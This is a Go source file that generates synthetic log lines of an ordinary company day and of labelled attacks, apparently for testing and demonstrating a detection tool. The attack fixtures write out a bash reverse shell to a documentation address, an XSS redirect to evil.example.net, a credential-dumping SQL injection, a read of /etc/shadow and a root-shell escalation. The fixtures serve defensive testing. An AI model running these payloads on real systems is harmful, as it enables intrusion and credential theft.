// Package demo makes log lines of an invented company: ordinary days, and
// attacks. The tests use them, and so does the demonstration, where they go the
// same way as real ones. All addresses are reserved for documentation.
package demo

import (
	"fmt"
	"math/rand/v2"
	"slices"
	"strings"
	"time"
)

// Attack is an attack as it appears in the logs of the systems that are
// attacked.
type Attack struct {
	Name   string
	Src    string   // the attacker
	Format string   // empty = Tameng has to find out itself
	Lines  []string // %s is the time of the line
	stamp  string
	step   time.Duration
}

const (
	syslogTime = "Jan _2 15:04:05"
	webTime    = "02/Jan/2006:15:04:05 -0700"
	isoTime    = time.RFC3339Nano
)

func repeat(n int, f func(i int) string) (out []string) {
	for i := range n {
		out = append(out, f(i))
	}
	return out
}

func web(ip, method, path string, status int, agent string) string {
	return ip + ` - - [%s] "` + method + ` ` + strings.ReplaceAll(path, "%", "%%") + ` HTTP/1.1" ` + fmt.Sprint(status) + ` 512 "-" "` + agent + `"`
}

const browser = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"

// Attacks lists the examples.
func Attacks() []Attack {
	paths := []string{"admin", "backup", "old", "test", "dev", "tmp", "config", "db", "logs", "private", "phpmyadmin", "wp-admin", "manager", "console", "cgi-bin", "server-status", "uploads", "install", "setup", "api-docs", "swagger", "actuator", "debug", "status", "staging", "beta", "data", "dump", "sql", "export", "files", "secret", "hidden", "panel", "portal", "root", "shell", "user", "users", "www"}
	return []Attack{
		{"SSH brute force", "203.0.113.11", "", append(repeat(14, func(i int) string {
			return fmt.Sprintf("%%s web-1 sshd[%d]: Failed password for root from 203.0.113.11 port %d ssh2", 2000+i, 40000+i)
		}), "%s web-1 sshd[2100]: Accepted password for root from 203.0.113.11 port 41000 ssh2"), syslogTime, 2 * time.Second},
		{"Port scan", "203.0.113.12", "", repeat(40, func(i int) string {
			return fmt.Sprintf("%%s fw-1 kernel: [UFW BLOCK] IN=eth0 OUT= MAC=00:00:00:00:00:00 SRC=203.0.113.12 DST=192.0.2.10 LEN=44 TOS=0x00 PREC=0x00 TTL=50 ID=%d PROTO=TCP SPT=51000 DPT=%d WINDOW=1024 RES=0x00 SYN URGP=0", i, 20+i*7)
		}), syslogTime, 100 * time.Millisecond},
		{"Directory enumeration", "203.0.113.13", "", repeat(40, func(i int) string { return web("203.0.113.13", "GET", "/"+paths[i%len(paths)]+"/", 404, browser) }), webTime, 200 * time.Millisecond},
		{"SQL injection", "203.0.113.14", "", repeat(6, func(i int) string {
			return web("203.0.113.14", "GET", fmt.Sprintf("/product?id=%d%%27%%20UNION%%20SELECT%%20username,password%%20FROM%%20users--%%20-", i), 500, browser)
		}), webTime, time.Second},
		{"Cross-site scripting", "203.0.113.15", "", repeat(4, func(i int) string {
			return web("203.0.113.15", "GET", fmt.Sprintf("/search?q=%%3Cscript%%3Edocument.location=%%27//evil.example.net/%d%%27%%3C/script%%3E", i), 200, browser)
		}), webTime, time.Second},
		{"Password spraying", "203.0.113.16", "", append(repeat(24, func(i int) string {
			return fmt.Sprintf(`{"@timestamp":"%%s","event":{"category":"authentication","action":"login","outcome":"failure"},"service":{"name":"shop"},"user":{"name":"user%02d"},"source":{"ip":"203.0.113.16"}}`, i)
		}), `{"@timestamp":"%s","event":{"category":"authentication","action":"login","outcome":"success"},"service":{"name":"shop"},"user":{"name":"user07"},"source":{"ip":"203.0.113.16"}}`), isoTime, 3 * time.Second},
		{"Suspicious login sequence", "203.0.113.17", "", append(append(append(repeat(40, func(i int) string {
			return fmt.Sprintf("%%s fw-1 kernel: [UFW BLOCK] IN=eth0 OUT= MAC=00:00:00:00:00:00 SRC=203.0.113.17 DST=192.0.2.20 LEN=44 TOS=0x00 PREC=0x00 TTL=50 ID=%d PROTO=TCP SPT=51000 DPT=%d WINDOW=1024 RES=0x00 SYN URGP=0", i, 20+i*7)
		}), repeat(12, func(i int) string {
			return fmt.Sprintf("%%s db-1 sshd[%d]: Failed password for deploy from 203.0.113.17 port %d ssh2", 3000+i, 42000+i)
		})...), "%s db-1 sshd[3100]: Accepted password for deploy from 203.0.113.17 port 43000 ssh2"),
			"%s db-1 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow",
			"%s db-1 useradd[3200]: new user: name=support, UID=1002, GID=1002, home=/home/support, shell=/bin/bash"), syslogTime, 2 * time.Second},
		{"Privilege escalation", "", "", []string{
			"%s app-1 sudo: www-data : TTY=unknown ; PWD=/var/www ; USER=root ; COMMAND=/usr/bin/find . -exec /bin/sh ;",
			"%s app-1 useradd[411]: new user: name=sysadm, UID=0, GID=0, home=/root, shell=/bin/bash",
		}, syslogTime, time.Second},
		{"Suspicious process", "", "tameng-agent", []string{
			`{"tameng":"agent","time":"%s","dataset":"linux.process","category":"process","action":"started","log":{"category":"process_creation","product":"linux"},"fields":{"host.name":"app-2","process.executable":"/usr/bin/bash","process.command_line":"bash -c bash -i >& /dev/tcp/198.51.100.77/4444 0>&1","process.parent.executable":"/usr/sbin/nginx","user.name":"www-data"}}`,
		}, isoTime, time.Second},
		{"Match with threat intelligence", "203.0.113.200", "", append(repeat(3, func(i int) string {
			return web("203.0.113.200", "GET", "/", 200, browser)
		}), `{"@timestamp":"%s","event":{"category":"authentication","action":"login","outcome":"success"},"service":{"name":"shop"},"user":{"name":"user30"},"source":{"ip":"203.0.113.200"}}`), "mixed", time.Second},
	}
}

// Line is a line of a log and its time.
type Line struct {
	At     time.Time
	Text   string
	Format string // as in Attack
}

// At puts the times into the lines, so that the last one happens at a time.
func (a Attack) At(last time.Time) []Line {
	out := make([]Line, len(a.Lines))
	for i, l := range a.Lines {
		t := last.Add(-time.Duration(len(a.Lines)-1-i) * a.step).UTC()
		layout := a.stamp
		if layout == "mixed" {
			if layout = webTime; strings.HasPrefix(l, "{") {
				layout = isoTime
			}
		}
		out[i] = Line{t, fmt.Sprintf(l, t.Format(layout)), a.Format}
	}
	return out
}

// Text joins the lines.
func Text(l []Line) string {
	var b strings.Builder
	for _, x := range l {
		b.WriteString(x.Text + "\n")
	}
	return b.String()
}

// Ordinary is a working day of a small company with a shop: people who mistype
// their passwords, an office behind one address, crawlers, monitoring, backups
// and administrators who do their work. The numbers are drawn at random with a
// fixed start, so that every run is the same.
func Ordinary(end time.Time) []Line {
	r := rand.New(rand.NewPCG(7, 7))
	start := end.Add(-8 * time.Hour)
	at := func() time.Time { return start.Add(time.Duration(r.Int64N(int64(8*time.Hour - time.Minute)))).UTC() }
	var all []Line
	put := func(t time.Time, text string) { all = append(all, Line{At: t, Text: text}) }
	add := func(t time.Time, layout, f string, a ...any) {
		put(t, t.Format(layout)+" "+fmt.Sprintf(f, a...))
	}
	page := func(t time.Time, ip, method, path string, status int, agent string) {
		put(t, fmt.Sprintf(`%s - - [%s] "%s %s HTTP/1.1" %d %d "-" "%s"`, ip, t.Format(webTime), method, path, status, 200+r.IntN(40000), agent))
	}
	words := []string{"red shoes", "o'neill jacket", "50% off", "select size", "union jack mug", "drop shoulder tee", "C++ book", "<3 gift", "tom & jerry", "café"}
	// Visitors, a few hundred.
	for v := range 300 {
		ip, t := fmt.Sprintf("198.51.100.%d", 1+v%250), at()
		for range 3 + r.IntN(20) {
			t = t.Add(time.Duration(1+r.IntN(40)) * time.Second)
			switch r.IntN(9) {
			case 0:
				page(t, ip, "GET", "/search?q="+strings.NewReplacer(" ", "+", "%", "%25", "&", "%26", "<", "%3C", "'", "%27", "é", "%C3%A9").Replace(words[r.IntN(len(words))]), 200, browser)
			case 1:
				page(t, ip, "GET", "/favicon.ico", 404, browser)
			case 2:
				page(t, ip, "POST", "/cart", 302, browser)
			default:
				page(t, ip, "GET", fmt.Sprintf("/product/%d", r.IntN(5000)), 200, browser)
			}
		}
	}
	// A crawler follows old links, monitoring asks every minute.
	for i := range 150 {
		page(at(), "192.0.2.66", "GET", fmt.Sprintf("/product/%d", 90000+i*7), []int{200, 200, 200, 404}[r.IntN(4)], "Mozilla/5.0 (compatible; ExampleBot/2.1; +https://example.com/bot)")
	}
	for i := range 8 * 60 {
		page(start.Add(time.Duration(i)*time.Minute).UTC(), "10.0.0.5", "GET", "/healthz", 200, "monitor/1.0")
	}
	// Eighty people log in from the office, some of them mistype.
	for i := range 80 {
		t := at()
		login := func(t time.Time, outcome string) {
			put(t, fmt.Sprintf(`{"@timestamp":"%s","event":{"category":"authentication","action":"login","outcome":"%s"},"service":{"name":"shop"},"user":{"name":"person%02d"},"source":{"ip":"192.0.2.99"}}`, t.Format(isoTime), outcome, i))
		}
		for range []int{0, 0, 0, 0, 1, 1, 2, 3}[r.IntN(8)] {
			login(t, "failure")
			t = t.Add(time.Duration(5+r.IntN(30)) * time.Second)
		}
		login(t, "success")
	}
	// Administrators work on the servers, and cron runs.
	for i := range 40 {
		t, who, port := at(), []string{"alice", "bob"}[i%2], 50000+i
		if r.IntN(5) == 0 {
			add(t, syslogTime, "app-%d sshd[%d]: Failed password for %s from 10.0.0.%d port %d ssh2", 1+i%4, 5000+i, who, 20+i%2, port)
		}
		add(t.Add(4*time.Second), syslogTime, "app-%d sshd[%d]: Accepted publickey for %s from 10.0.0.%d port %d ssh2: ED25519 SHA256:0000000000000000000000000000000000000000000", 1+i%4, 5000+i, who, 20+i%2, port)
		add(t.Add(60*time.Second), syslogTime, "app-%d sudo:    %s : TTY=pts/0 ; PWD=/home/%s ; USER=root ; COMMAND=/usr/bin/%s", 1+i%4, who, who, []string{"systemctl restart nginx", "apt-get update", "journalctl -u nginx", "tail -f /var/log/nginx/error.log"}[r.IntN(4)])
	}
	for i := range 8 * 12 {
		add(start.Add(time.Duration(i)*5*time.Minute).UTC(), syslogTime, "app-1 CRON[%d]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)", 9000+i)
	}
	// The firewall refuses the usual noise of the internet, one packet at a time.
	for i := range 400 {
		add(at(), syslogTime, "fw-1 kernel: [UFW BLOCK] IN=eth0 OUT= MAC=00:00:00:00:00:00 SRC=198.18.%d.%d DST=192.0.2.10 LEN=44 TOS=0x00 PREC=0x00 TTL=50 ID=%d PROTO=TCP SPT=51000 DPT=%d WINDOW=1024 RES=0x00 SYN URGP=0", r.IntN(250), r.IntN(250), i, []int{22, 23, 80, 443, 445, 3389, 8080}[r.IntN(7)])
	}
	Sort(all)
	return all
}

// Sort brings lines into the order in which they happened.
func Sort(l []Line) {
	slices.SortStableFunc(l, func(a, b Line) int { return a.At.Compare(b.At) })
}
